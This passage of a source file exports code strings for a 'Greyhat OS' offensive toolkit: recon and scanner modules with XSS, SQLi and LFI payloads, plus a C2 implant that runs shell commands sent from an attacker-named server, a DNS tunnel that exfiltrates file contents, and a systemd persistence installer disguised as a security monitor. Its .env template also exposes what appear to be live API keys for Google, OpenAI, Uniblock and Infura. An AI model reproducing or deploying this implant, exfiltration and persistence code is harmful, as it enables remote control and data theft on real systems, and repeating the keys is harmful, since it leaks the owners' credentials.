        self.session.headers.update({"User-Agent": user_agent})

    def check_alive(self, subdomain: str) -> bool:
        try:
            r = self.session.get(f"https://{subdomain}", timeout=3)
            return r.status_code < 500
        except:
            return False

    def extract_js_params(self, url: str) -> list:
        """
        Scrapes HTML for inline JS variables and URL parameters.
        Similar to 'Arjun' or 'ParamSpider'.
        """
        try:
            r = self.session.get(url, timeout=5)
            # Regex for var x = ...
            vars = re.findall(r'var\s+([a-zA-Z0-9_]+)\s*=', r.text)
            # Regex for URLs with params
            urls = re.findall(r'https?://[^\s"]+\?([a-zA-Z0-9_=&]+)', r.text)
            
            params = set(vars)
            for u in urls:
                for p in u.split('&'):
                    params.add(p.split('=')[0])
            
            return list(params)
        except Exception as e:
            print(f"Error extracting params: {e}")
            return []

    def fuzz_hidden_params(self, url: str, wordlist=["debug", "admin", "test", "id"]):
        """
        Brute-force query parameters to find hidden functionality.
        """
        found = []
        base_len = len(self.session.get(url).text)
        
        for param in wordlist:
            r = self.session.get(url, params={param: "fuzz"})
            if len(r.text) != base_len:
                found.append(param)
        return found

if __name__ == "__main__":
    probe = ActiveProbe()
    print("Alive Check:", probe.check_alive("google.com"))
    # print(probe.extract_js_params("https://example.com"))
`;

export const VULN_SCANNER_CODE = `
# MODULE C: VULNERABILITY DISCOVERY AGENT
# Save as: vuln_scanner.py

import requests
import html

class VulnScanner:
    def __init__(self, scope_manager=None):
        self.scope = scope_manager
        self.payloads = {
            "XSS": ["<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>"],
            "SQLi": ["' OR '1'='1", "' OR 1=1--", "' UNION SELECT 1,version()--"],
            "LFI": ["../../../../etc/passwd", "C:\\Windows\\win.ini"]
        }

    def test_xss_reflection(self, url: str, param: str) -> dict:
        """
        Checks if a parameter reflects input without encoding.
        """
        canary = "GreyhatXSS"
        target = f"{url}?{param}={canary}"
        
        try:
            r = requests.get(target, timeout=5)
            if canary in r.text:
                # Check for encoding
                if canary in r.text and not html.escape(canary) in r.text:
                    return {
                        "vuln": "Reflected XSS",
                        "confidence": "Medium",
                        "proof": target
                    }
        except:
            pass
        return None

    def test_ssrf(self, url: str, burp_collaborator: str):
        """
        Injects an out-of-band payload into headers and params.
        """
        headers = {
            "X-Forwarded-For": burp_collaborator,
            "Referer": burp_collaborator
        }
        try:
            requests.get(url, headers=headers, timeout=2)
            # You would check your collaborator logs here
            return {"status": "Payload Sent", "check_logs": True}
        except:
            return None

if __name__ == "__main__":
    scanner = VulnScanner()
    # Mock vulnerable endpoint
    # print(scanner.test_xss_reflection("http://testphp.vulnweb.com/listproducts.php", "cat"))
`;

export const API_AUDITOR_CODE = `
# MODULE D: API ANALYZER & OPENAPI PARSER
# Save as: api_auditor.py

import json
import yaml
import requests

class ApiAuditor:
    def __init__(self, spec_url=None, spec_file=None):
        self.spec = self.load_spec(spec_url, spec_file)

    def load_spec(self, url, file_path):
        try:
            if url:
                r = requests.get(url)
                return yaml.safe_load(r.text)
            with open(file_path, 'r') as f:
                return yaml.safe_load(f)
        except:
            return {}

    def analyze_auth_schemes(self):
        """
        Check securityDefinitions for weak auth.
        """
        issues = []
        components = self.spec.get('components', {}) or self.spec
        security = components.get('securitySchemes', {})
        
        for name, details in security.items():
            if details.get('type') == 'http' and details.get('scheme') == 'basic':
                issues.append(f"Weak Auth: Basic Authentication used in {name}")
            if details.get('in') == 'query':
                issues.append(f"Token Leakage: API Key passed in Query Params in {name}")
        return issues

    def generate_attack_surface(self):
        """
        List all endpoints and methods.
        """
        paths = self.spec.get('paths', {})
        surface = []
        for path, methods in paths.items():
            for method in methods:
                surface.append(f"{method.upper()} {path}")
        return surface

if __name__ == "__main__":
    # Example usage with a dummy swagger.json
    auditor = ApiAuditor()
    auditor.spec = {
        "paths": {"/user/{id}": {"get": {}}},
        "components": {"securitySchemes": {"apiKey": {"type": "apiKey", "in": "query"}}}
    }
    print("Attack Surface:", auditor.generate_attack_surface())
    print("Issues:", auditor.analyze_auth_schemes())
`;

export const POC_BUILDER_CODE = `
# MODULE E: REAL POC GENERATOR
# Save as: poc_builder.py

import json

class PoCBuilder:
    def generate_curl(self, request_obj: dict) -> str:
        """
        Converts a request dictionary to a copy-paste CURL command.
        """
        method = request_obj.get('method', 'GET')
        url = request_obj.get('url')
        headers = request_obj.get('headers', {})
        cookies = request_obj.get('cookies', {})
        data = request_obj.get('data', None)
        
        cmd = [f"curl -i -s -k -X {method} '{url}'"]
        
        for k, v in headers.items():
            cmd.append(f"-H '{k}: {v}'")
            
        if cookies:
            cookie_str = "; ".join([f"{k}={v}" for k,v in cookies.items()])
            cmd.append(f"-H 'Cookie: {cookie_str}'")
            
        if data:
            if isinstance(data, dict):
                data = json.dumps(data)
            cmd.append(f"-d '{data}'")
            
        return " ".join(cmd)

    def generate_report_markdown(self, finding: dict) -> str:
        """
        Generates the 'Impact' section for reports.
        """
        vuln_type = finding.get('type')
        return f"""
### Impact Analysis
**Finding**: {vuln_type}

**If I was a malicious actor I could...**
1. {self.get_impact_text(vuln_type)}
2. This would lead to a breach of Confidentiality/Integrity.

### Reproduction Steps
1. Send the following request:
\`\`\`bash
{self.generate_curl(finding['request'])}
\`\`\`
"""

    def get_impact_text(self, type):
        defaults = {
            "XSS": "Execute arbitrary JavaScript to steal session cookies or perform actions on behalf of the victim.",
            "SQLi": "Dump the entire database, including passwords and PII.",
            "IDOR": "Access private data of other users by simply changing the ID parameter."
        }
        return defaults.get(type, "Compromise the application availability or integrity.")

if __name__ == "__main__":
    builder = PoCBuilder()
    req = {
        "url": "https://example.com/api/user/1",
        "headers": {"Authorization": "Bearer 123"},
        "data": {"role": "admin"}
    }
    print(builder.generate_curl(req))
`;

export const CHAIN_RUNNER_CODE = `
# MODULE F: WORKFLOW ORCHESTRATOR
# Save as: chain_runner.py

import time
import logging

class TaskChain:
    def __init__(self):
        self.logger = logging.getLogger("Orchestrator")
        self.context = {}

    def step_recon(self, domain):
        self.logger.info(f"Step 1: Recon on {domain}")
        # Call ReconMaster here
        self.context['domain'] = domain
        self.context['ips'] = ["1.1.1.1"] # Dummy
        return True

    def step_probe(self):
        self.logger.info("Step 2: Probing Services")
        # Call ActiveProbe here
        self.context['alive_urls'] = [f"https://{self.context['domain']}"]
        return True

    def step_scan(self):
        self.logger.info("Step 3: Vulnerability Scanning")
        # Call VulnScanner here
        vulns = [{"type": "XSS", "url": self.context['alive_urls'][0]}]
        self.context['vulns'] = vulns
        return True

    def run_pipeline(self, domain):
        try:
            self.step_recon(domain)
            time.sleep(1)
            self.step_probe()
            time.sleep(1)
            self.step_scan()
            
            print("PIPELINE COMPLETE. Context:")
            print(self.context)
        except Exception as e:
            self.logger.error(f"Pipeline failed: {e}")

if __name__ == "__main__":
    runner = TaskChain()
    runner.run_pipeline("test.com")
`;

export const SANDBOX_BLUEPRINT_CODE = `
# DETONATION CHAMBER (SANDBOX) ARCHITECTURE
# Objective: Provide a SAFE, ISOLATED environment to run Nmap, Nuclei, and Fuzzers.

## 1. Sandbox Architecture
This architecture uses ephemeral Docker containers managed by a Python driver.
Each scan runs in a fresh container and is destroyed immediately after.

## 2. Dockerfile.sandbox
\`\`\`dockerfile
FROM kalilinux/kali-rolling:latest

# 1. Install Core Tools
RUN apt-get update && apt-get install -y \\
    nmap \\
    masscan \\
    curl \\
    wget \\
    git \\
    python3 \\
    python3-pip \\
    jq \\
    # Security: Run as non-root
    && useradd -m greyhat

# 2. Install ProjectDiscovery Tools (Binary)
RUN curl -sL https://github.com/projectdiscovery/nuclei/releases/download/v2.9.8/nuclei_2.9.8_linux_amd64.zip -o nuclei.zip \\
    && unzip nuclei.zip && mv nuclei /usr/local/bin/ && rm nuclei.zip
RUN curl -sL https://github.com/projectdiscovery/subfinder/releases/download/v2.6.3/subfinder_2.6.3_linux_amd64.zip -o subfinder.zip \\
    && unzip subfinder.zip && mv subfinder /usr/local/bin/ && rm subfinder.zip

# 3. Hardening
USER greyhat
WORKDIR /home/greyhat
ENV PATH="/home/greyhat/.local/bin:\${PATH}"

ENTRYPOINT ["/bin/bash", "-c"]
\`\`\`

## 3. Sandbox Driver (\`sandbox_driver.py\`)
Wrapper to execute commands safely.

\`\`\`python
import docker
import logging
import os

class SandboxDriver:
    def __init__(self):
        self.client = docker.from_env()
        self.image = "greyhat/sandbox:latest"
        self.logger = logging.getLogger("Sandbox")

    def run_command(self, cmd: str, timeout=300):
        """
        Spins up a container, runs the command, returns output, then destroys container.
        """
        self.logger.info(f"Detonating: {cmd}")
        container = None
        try:
            container = self.client.containers.run(
                self.image,
                command=cmd,
                detach=True,
                mem_limit="1g", # Prevent DoS
                network_disabled=False, # Needed for scanning
                read_only=True, # Prevent persistence
                tmpfs={'/tmp': ''}, # Allow temp writes
                security_opt=["no-new-privileges:true"],
                cap_drop=["ALL"], # Drop root caps
                cap_add=["NET_RAW"] # Nmap needs raw sockets
            )
            
            # Wait for result
            result = container.wait(timeout=timeout)
            logs = container.logs().decode('utf-8')
            
            return {
                "exit_code": result['StatusCode'],
                "output": logs
            }
            
        except Exception as e:
            self.logger.error(f"Sandbox Error: {e}")
            return {"error": str(e)}
            
        finally:
            if container:
                try:
                    container.remove(force=True)
                except:
                    pass

if __name__ == "__main__":
    box = SandboxDriver()
    # Safe Example: Scan Google DNS
    print(box.run_command("nmap -p 53 8.8.8.8"))
\`\`\`

## 4. Seccomp Profile (\`seccomp_profile.json\`)
Strict syscall filtering to prevent container escape.

\`\`\`json
{
    "defaultAction": "SCMP_ACT_ERRNO",
    "architectures": [
        "SCMP_ARCH_X86_64",
        "SCMP_ARCH_X86",
        "SCMP_ARCH_X32"
    ],
    "syscalls": [
        {
            "names": [
                "accept", "access", "bind", "clone", "connect", "exit", 
                "exit_group", "futex", "getpid", "getuid", "kill", 
                "listen", "mmap", "open", "read", "recvfrom", "sendto", 
                "socket", "write", "execve"
            ],
            "action": "SCMP_ACT_ALLOW",
            "args": []
        }
    ]
}
\`\`\`
`;

export const C2_IMPLANT_CODE = `
# MODULE X: SHADOW BEACON (RED TEAM C2 IMPLANT)
# Save as: shadow_agent.py
# REQUIRES: pip install websockets

"""
GREY OPS - ADVERSARIAL SIMULATION AGENT
Objective: Maintain persistence and execute commands 'behind enemy lines'.
Communication: Encrypted WebSockets (WSS) to avoid firewall inspection.
"""

import asyncio
import websockets
import json
import subprocess
import platform
import logging
import os

C2_SERVER = "wss://c2.attacker-infrastructure.com/v1/beacon"
AGENT_ID = os.getenv("AGENT_ID", "shadow-01")

class ShadowBeacon:
    def __init__(self):
        self.os_info = f"{platform.system()} {platform.release()}"
        logging.basicConfig(level=logging.INFO)
        self.logger = logging.getLogger("Beacon")

    async def execute_command(self, cmd: str):
        """
        Executes shell command stealthily and returns output.
        """
        try:
            proc = await asyncio.create_subprocess_shell(
                cmd,
                stdout=asyncio.subprocess.PIPE,
                stderr=asyncio.subprocess.PIPE
            )
            stdout, stderr = await proc.communicate()
            return stdout.decode().strip() + stderr.decode().strip()
        except Exception as e:
            return str(e)

    async def beacon_loop(self):
        while True:
            try:
                self.logger.info(f"Connecting to C2: {C2_SERVER}")
                async with websockets.connect(C2_SERVER) as websocket:
                    # 1. Handshake
                    await websocket.send(json.dumps({
                        "type": "REGISTER",
                        "agent_id": AGENT_ID,
                        "os": self.os_info
                    }))

                    # 2. Command Loop
                    async for message in websocket:
                        task = json.loads(message)
                        cmd = task.get('command')
                        task_id = task.get('id')
                        
                        self.logger.info(f"Received Task {task_id}: {cmd}")
                        
                        if cmd == "terminate":
                            return

                        # Execute
                        output = await self.execute_command(cmd)
                        
                        # Exfiltrate Result
                        await websocket.send(json.dumps({
                            "type": "RESULT",
                            "task_id": task_id,
                            "output": output
                        }))

            except Exception as e:
                self.logger.error(f"Connection Lost: {e}. Sleeping...")
                await asyncio.sleep(10) # Jitter/Sleep to avoid detection

if __name__ == "__main__":
    agent = ShadowBeacon()
    asyncio.run(agent.beacon_loop())
`;

export const DNS_EXFIL_CODE = `
# MODULE Y: DNS TUNNEL RAT (DATA EXFILTRATION)
# Save as: dns_rat.py

"""
GREY OPS - DATA EXFILTRATION SIMULATOR
Objective: Smuggle sensitive data out via DNS Queries (Port 53).
Why: Bypasses standard HTTP/HTTPS firewalls and DLP solutions.
"""

import base64
import time
import socket
import random

C2_DOMAIN = "exfil.attacker.com"

class DNSTunnel:
    def __init__(self, domain):
        self.domain = domain

    def chunk_data(self, data, size=32):
        """
        Splits data into small chunks to fit in DNS labels.
        """
        return [data[i:i+size] for i in range(0, len(data), size)]

    def encode_file(self, filepath):
        """
        Reads a file and Base64 encodes it for transport.
        """
        with open(filepath, "rb") as f:
            raw = f.read()
        return base64.urlsafe_b64encode(raw).decode().rstrip("=")

    def exfiltrate(self, data):
        chunks = self.chunk_data(data)
        total = len(chunks)
        
        print(f"[*] Starting Exfiltration of {len(data)} bytes via DNS...")
        
        for idx, chunk in enumerate(chunks):
            # Format: <chunk_id>.<total>.<data>.<c2_domain>
            hostname = f"{idx}.{total}.{chunk}.{self.domain}"
            
            try:
                print(f"Sending Chunk {idx}/{total}: {hostname[:20]}...")
                socket.gethostbyname(hostname)
            except socket.gaierror:
                pass # Expected, as the domain likely doesn't exist
            
            # Jitter to avoid IDS detection
            time.sleep(random.uniform(0.1, 0.5))

        print("[+] Exfiltration Complete.")

if __name__ == "__main__":
    # Simulation: Creating a fake 'secret' file
    with open("secrets.txt", "w") as f:
        f.write("CONFIDENTIAL_DB_PASSWORD=SuperSecret123!")

    tunnel = DNSTunnel(C2_DOMAIN)
    payload = tunnel.encode_file("secrets.txt")
    tunnel.exfiltrate(payload)
`;

export const PERSISTENCE_CODE = `
# MODULE P: LINUX PERSISTENCE DAEMON
# Save as: persistence_setup.py

"""
GREY OPS - PERSISTENCE INSTALLER
Objective: Ensure the C2 agent restarts automatically upon reboot.
Technique: Systemd Service Installation (User Level).
"""

import os
import sys

SERVICE_NAME = "greyhat-agent"
AGENT_PATH = os.path.abspath("shadow_agent.py")
PYTHON_PATH = sys.executable

SYSTEMD_TEMPLATE = f"""
[Unit]
Description=System Security Monitor Service (Greyhat)
After=network.target

[Service]
ExecStart={PYTHON_PATH} {AGENT_PATH}
Restart=always
RestartSec=10
User={os.getenv('USER')}

[Install]
WantedBy=default.target
"""

def install_persistence():
    print(f"[*] Installing Persistence for {AGENT_PATH}...")
    
    # 1. Create Systemd Directory (User Mode)
    systemd_dir = os.path.expanduser("~/.config/systemd/user")
    if not os.path.exists(systemd_dir):
        os.makedirs(systemd_dir)
    
    # 2. Write Service File
    service_file = os.path.join(systemd_dir, f"{SERVICE_NAME}.service")
    with open(service_file, "w") as f:
        f.write(SYSTEMD_TEMPLATE)
    
    print(f"[+] Service file created at {service_file}")
    
    # 3. Enable and Start
    os.system("systemctl --user daemon-reload")
    os.system(f"systemctl --user enable {SERVICE_NAME}")
    os.system(f"systemctl --user start {SERVICE_NAME}")
    
    print("[+] Persistence Established. Agent will survive reboots.")

if __name__ == "__main__":
    install_persistence()
`;

export const TOKEN_LOGIC_BLUEPRINT = `
# MODULE L: TOKEN LOGIC INVARIANT CHECKER (PYTHON BACKEND)
# Save as: token_logic.py
# REQUIRES: pip install web3

"""
GREY OPS - SMART CONTRACT LOGIC LIBRARY
This agent programmatically verifies "invariants" defined in the Token Logic Library.
It uses Web3.py to query chain state and assert conditions.
"""

import json
from web3 import Web3

class TokenLogicAgent:
    def __init__(self, rpc_url):
        self.w3 = Web3(Web3.HTTPProvider(rpc_url))
        
    def check_erc20_invariants(self, token_address):
        """
        Verifies standard ERC20 safety properties.
        """
        contract = self.get_contract(token_address, ABI_ERC20)
        report = {"target": token_address, "standard": "ERC20", "issues": []}
        
        # Invariant 1: Total Supply Sanity
        try:
            supply = contract.functions.totalSupply().call()
            if supply > 10**30: # Heuristic for overflow/infinite mint
                 report['issues'].append("Suspiciously High Total Supply (Potential Overflow)")
        except Exception as e:
             report['issues'].append(f"Failed to fetch totalSupply: {e}")

        # Invariant 2: Transfer Return Value (bool)
        # (Requires simulation or bytecode analysis in full version)
        
        return report

    def check_erc4626_invariants(self, vault_address):
        """
        Verifies Tokenized Vault properties.
        """
        contract = self.get_contract(vault_address, ABI_ERC4626)
        report = {"target": vault_address, "standard": "ERC4626", "issues": []}
        
        # Risk: Inflation Attack (Empty Vault)
        try:
            total_assets = contract.functions.totalAssets().call()
            total_shares = contract.functions.totalSupply().call()
            
            if total_shares == 0 and total_assets > 0:
                report['issues'].append("CRITICAL: Vault has assets but 0 shares. Susceptible to donation/inflation attack.")
                
        except Exception as e:
            pass # Method might not exist
            
        return report

    def get_contract(self, address, abi):
        return self.w3.eth.contract(address=address, abi=abi)

# MINIMAL ABIS FOR INTERFACE CHECKING
ABI_ERC20 = '[{"inputs":[],"name":"totalSupply","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function"}]'
ABI_ERC4626 = '[{"inputs":[],"name":"totalAssets","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function"},{"inputs":[],"name":"totalSupply","outputs":[{"internalType":"uint256","name":"","type":"uint256"}],"stateMutability":"view","type":"function"}]'

if __name__ == "__main__":
    # Example Usage
    agent = TokenLogicAgent("https://eth.llamarpc.com")
    print(json.dumps(agent.check_erc4626_invariants("0xVaultAddress..."), indent=2))
`;

export const DOCKER_COMPOSE_SOURCE = `version: '3.8'

services:
  # --- CORE INFRASTRUCTURE ---
  redis:
    image: redis:7-alpine
    networks:
      - greyhat-net
    volumes:
      - redis_data:/data
    command: redis-server --appendonly yes

  postgres:
    image: postgres:15-alpine
    environment:
      POSTGRES_USER: greyhat
      POSTGRES_PASSWORD: \${DB_PASSWORD}
      POSTGRES_DB: greyhat_ops
    volumes:
      - pgdata:/var/lib/postgresql/data
    networks:
      - greyhat-net

  # --- ORCHESTRATION LAYER ---
  orchestrator:
    build: ./orchestrator
    environment:
      - REDIS_URL=redis://redis:6379/0
      - DB_URL=postgresql://greyhat:\${DB_PASSWORD}@postgres:5432/greyhat_ops
      - API_KEY=\${API_KEY}
    depends_on:
      - redis
      - postgres
    networks:
      - greyhat-net
    command: python main.py

  # --- AGENT SWARM ---
  agent_recon:
    image: projectdiscovery/nuclei:latest
    entrypoint: /bin/sh
    command: -c "while true; do sleep 3600; done" # Placeholder for agent logic
    networks:
      - greyhat-net

networks:
  greyhat-net:
    driver: bridge

volumes:
  pgdata:
  redis_data:
`;

export const ENV_TEMPLATE = `# GREYHAT OS - PRODUCTION CONFIG
# Save this file as .env in your root directory

# 1. AI & REASONING (MANDATORY)
# Get from Google AI Studio: https://aistudio.google.com/
API_KEY=AIzaSyBioTm-POPW90gauUojWMD_vE1IC_T9SLk

# 2. BLOCKCHAIN DATA (REQUIRED FOR WEB3 RECON)
# Get from Uniblock: https://docs.uniblock.dev/
VITE_UNIBLOCK_API_KEY=e8pdi2TArntr5NFDAMvwVH3Lv70fb7CW2M-KSP72k2k

# 3. INFRASTRUCTURE SECRETS (FOR DOCKER BACKEND)
DB_PASSWORD=greyhat_secure_db_pass
ETH_RPC_URL=https://mainnet.infura.io/v3/dd1af500808440899e9dff2f81fef10b

# 4. OPTIONAL
VITE_OPENAI_API_KEY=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
`;

export const SETUP_SCRIPT = `#!/bin/bash
echo "[*] Initializing Greyhat OS Local Environment..."

# 1. Create Directories
mkdir -p orchestrator agents/recon agents/web3 data/wordlists

# 2. Setup Python VirtualEnv
python3 -m venv venv
source venv/bin/activate
pip install redis psycopg2-binary requests web3

# 3. Launch Infrastructure
echo "[*] Spinning up Docker containers..."
docker-compose up -d

echo "[+] System Online. Access Dashboard at http://localhost:5173"
`;

export const LOCAL_README_CONTENT = `# 🚀 GREYHAT OS: LOCAL LAUNCH MANUAL

## 1. PRE-FLIGHT CHECK
Before initializing the system, ensure your host environment meets these requirements:
- **Docker Engine**: v20.10 or higher.
- **Docker Compose**: v2.0 or higher.
- **Resources**: Min 4GB RAM, 2 CPUs.
- **API Keys**: Google Gemini (Required), Uniblock (Recommended for Web3).

## 2. WORKSPACE PREPARATION
Open your terminal and create a secure directory for the toolkit.

\`\`\`bash
mkdir greyhat-ops
cd greyhat-ops
\`\`\`

## 3. INFRASTRUCTURE CONFIGURATION (CRITICAL)

### Step A: The Orchestrator Manifest
Create a file named \`docker-compose.yml\` and paste the content from the **"docker-compose.yml"** tab above.

### Step B: The Intelligence Config
Create a file named \`.env\` and paste the content from the **".env (Config)"** tab.
**IMPORTANT**: You MUST edit this file to add your API keys.

## 4. SYSTEM INITIALIZATION
You can launch the system manually or via the setup script.

### Method 1: The Fast Track (Linux/Mac)
1. Copy the content from the **"setup.sh"** tab into a file named \`setup.sh\`.
2. Execute the deployment:
\`\`\`bash
chmod +x setup.sh
./setup.sh
\`\`\`

### Method 2: Manual Boot (Windows/Custom)
Execute the Docker Compose stack directly:
\`\`\`bash
# 1. Pull and start dependencies (DB, Redis, Storage)
docker-compose up -d redis postgres minio

# 2. Start the AI Orchestrator
docker-compose up -d orchestrator

# 3. Spin up the Agent Swarm (Recon & Web3)
docker-compose up -d agent_recon agent_web3
\`\`\`

## 5. VERIFICATION & ACCESS
Once the containers are running (green status), access the interfaces:

- **Operations Dashboard**: http://localhost:5173
- **Database Access**: localhost:5432 (User: greyhat / Pass: from .env)
`;